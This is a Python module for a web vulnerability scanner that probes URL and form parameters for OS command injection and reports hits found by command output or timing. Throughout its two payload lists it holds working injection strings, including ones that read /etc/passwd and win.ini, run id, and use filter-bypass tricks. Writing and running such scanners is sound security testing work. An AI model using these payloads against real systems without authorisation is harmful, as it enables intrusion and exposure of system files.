"""Pure Python OS command injection scanner — no external tools needed."""
import html as _html
import os
import time
from urllib.parse import parse_qs, quote, quote_plus, urlencode, urlparse, urlunparse

import requests

from ._throttle import (
    BUTTON_FIELDS,
    browser_headers,
    capture_evidence,
    get_scanner_deadline,
    throttle,
    ua,
)

requests.packages.urllib3.disable_warnings()

ERROR_PROBES: list[tuple[str, str]] = [
    (";id",                       "uid="),
    ("|id",                       "uid="),
    ("&&id",                      "uid="),
    ("||id",                      "uid="),
    ("`id`",                      "uid="),
    ("$(id)",                     "uid="),
    (";cat /etc/passwd",          "root:x:0:0"),
    ("|cat /etc/passwd",          "root:x:0:0"),
    ("&&cat /etc/passwd",         "root:x:0:0"),
    ("$(cat /etc/passwd)",        "root:x:0:0"),
    ("`cat /etc/passwd`",         "root:x:0:0"),
    (";dir",                      "Directory of C:"),
    ("|dir",                      "Directory of C:"),
    ("&dir",                      "Volume in drive C"),
    (";ipconfig",                 "Windows IP Configuration"),
    ("|ipconfig",                 "Windows IP Configuration"),
    ("&ipconfig",                 "Windows IP Configuration"),
    (";type c:\\windows\\win.ini","[fonts]"),
    ("|type c:\\windows\\win.ini","[fonts]"),
    (";ping -c1 127.0.0.1",       "icmp_seq"),
    ("|ping -c1 127.0.0.1",       "icmp_seq"),
    ("&&ping -c1 127.0.0.1",      "icmp_seq"),
    ("%0aid",                     "uid="),
    ("%0a id",                    "uid="),
    ("%0d%0aid",                  "uid="),
    ("%0a%0d id",                 "uid="),
    (";%0a id",                   "uid="),
    ("|%0aid",                    "uid="),
    (";${IFS}id",                 "uid="),
    ("|${IFS}id",                 "uid="),
    (";$IFS$9id",                 "uid="),
    (";$IFS$1id",                 "uid="),
    (";{id}",                     "uid="),
    ("127.0.0.1;id",              "uid="),
    ("127.0.0.1|id",              "uid="),
    ("127.0.0.1&&id",             "uid="),
    ("127.0.0.1||id",             "uid="),
    ("127.0.0.1`id`",             "uid="),
    ("127.0.0.1$(id)",            "uid="),
    ("localhost;id",              "uid="),
    ("localhost|id",              "uid="),
    (';`echo id|sh`',             "uid="),
    (';$(echo id|sh)',            "uid="),
    (';bash -c id',               "uid="),
    (';sh -c id',                 "uid="),
    (';/bin/id',                  "uid="),
    (';/usr/bin/id',              "uid="),
    (";id;id",                    "uid="),
    ("id;id",                     "uid="),
    ("1;id",                      "uid="),
    ("1|id",                      "uid="),
    ("1&&id",                     "uid="),
    ("1||id",                     "uid="),
    ("test`id`",                  "uid="),
    ("test$(id)",                 "uid="),
    ("test;id",                   "uid="),
    ("test|id",                   "uid="),
]

TIME_PROBES: list[tuple[str, int]] = [
    (";sleep 5",                  5),
    ("|sleep 5",                  5),
    ("&&sleep 5",                 5),
    ("||sleep 5",                 5),
    ("`sleep 5`",                 5),
    ("$(sleep 5)",                5),
    (";sleep${IFS}5",             5),
    (";`sleep 5`",                5),
    ("%;sleep 5;%",               5),
    (";sleep 5;",                 5),
    (";ping -c5 127.0.0.1",       4),
    ("|ping -c5 127.0.0.1",       4),
    ("&&ping -c5 127.0.0.1",      4),
    ("& timeout /T 5",            4),
    ("& ping -n 5 127.0.0.1",     4),
    ("| timeout /T 5",            4),
    (";bash -c 'sleep 5'",        5),
    (";/bin/sleep 5",             5),
    (";$(sleep 5)",               5),
    ("|$(sleep 5)",               5),
]


def _strip_reflection(text: str, payload: str) -> str:
    """Remove the payload as echoed back (raw, HTML-escaped, URL-encoded) so it can't match itself."""
    for variant in {payload, _html.escape(payload), _html.escape(payload, quote=False),
                    quote(payload, safe=""), quote_plus(payload)}:
        text = text.replace(variant, "")
    return text


def _test_param(send, base_low: str, base_time: float, label: str, deadline: float,
                output_callback=None) -> dict | None:
    """Run error-based, then time-based probes through send(payload, timeout) -> (resp, secs, url)."""
    req_timeout = max(5.0, base_time * 2 + 3)

    for payload, expected in ERROR_PROBES:
        if time.time() > deadline:
            return None
        try:
            resp, _, test_url = send(payload, req_timeout)
        except Exception:
            continue
        throttle()
        body = _strip_reflection(resp.text, payload).lower()
        if expected.lower() in body and expected.lower() not in base_low:
            if output_callback:
                output_callback(f"[red]CMDi (error)[/red] {payload} -> {expected}")
            return {"type": label, "method": "error-based", "payload": payload,
                    "url": test_url, "evidence": expected, **capture_evidence(resp)}

    for payload, delay in TIME_PROBES:
        if time.time() > deadline:
            return None
        need = base_time + delay - 1.0
        try:
            resp, secs, test_url = send(payload, base_time + delay + 6)
            if secs < need:
                continue
            _, secs2, _ = send(payload, base_time + delay + 6)
            if secs2 < need:
                continue
        except Exception:
            continue
        throttle()
        if output_callback:
            output_callback(f"[red]CMDi (time)[/red] {payload} -> {secs:.1f}s")
        return {"type": label, "method": "time-based blind", "payload": payload, "url": test_url,
                "evidence": f"Response took {secs:.1f}s / {secs2:.1f}s vs {base_time:.1f}s baseline "
                            f"(payload asks for +{delay}s)", **capture_evidence(resp)}
    return None


def scan(url: str, post_data: dict = None, cookies: str = None,
         output_callback=None) -> list[dict]:
    """Test URL GET parameters and optional POST form fields for OS command injection."""
    parsed = urlparse(url)
    params = parse_qs(parsed.query, keep_blank_values=True)
    if not params and not post_data:
        return [{"info": "No URL parameters to test for CMDi."}]

    hdrs = browser_headers()
    if not cookies:
        cookies = os.environ.get("AMISAFE_COOKIE")
    if cookies:
        hdrs["Cookie"] = cookies
    session = requests.Session()

    def get_sender(param):
        def send(payload, timeout):
            q = dict(params)
            q[param] = [payload]
            test_url = urlunparse(parsed._replace(query=urlencode(q, doseq=True)))
            hdrs["User-Agent"] = ua()
            start = time.time()
            resp = session.get(test_url, headers=hdrs, timeout=timeout, verify=False)
            return resp, time.time() - start, test_url
        return send

    def post_sender(param):
        def send(payload, timeout):
            hdrs["User-Agent"] = ua()
            start = time.time()
            resp = session.post(url, data={**post_data, param: payload}, headers=hdrs,
                                timeout=timeout, verify=False)
            return resp, time.time() - start, url
        return send

    jobs = []
    try:
        if params:
            start = time.time()
            base = session.get(url, headers=hdrs, timeout=10, verify=False)
            base_time, base_low = time.time() - start, base.text.lower()
            jobs += [("CMDi", p, get_sender(p), base_low, base_time) for p in params]
        if post_data:
            start = time.time()
            base = session.post(url, data=post_data, headers=hdrs, timeout=10, verify=False)
            base_time, base_low = time.time() - start, base.text.lower()
            jobs += [("CMDi [POST]", p, post_sender(p), base_low, base_time)
                     for p in post_data if p.lower() not in BUTTON_FIELDS]
    except Exception:
        return [{"error": "Could not reach target for CMDi scan."}]

    findings = []
    end = time.time() + get_scanner_deadline()
    for i, (label, param, send, base_low, base_time) in enumerate(jobs):
        budget = (end - time.time()) / (len(jobs) - i)
        if budget <= 0:
            break
        hit = _test_param(send, base_low, base_time, label, time.time() + budget, output_callback)
        if hit:
            findings.append({**hit, "param": param})
    return findings
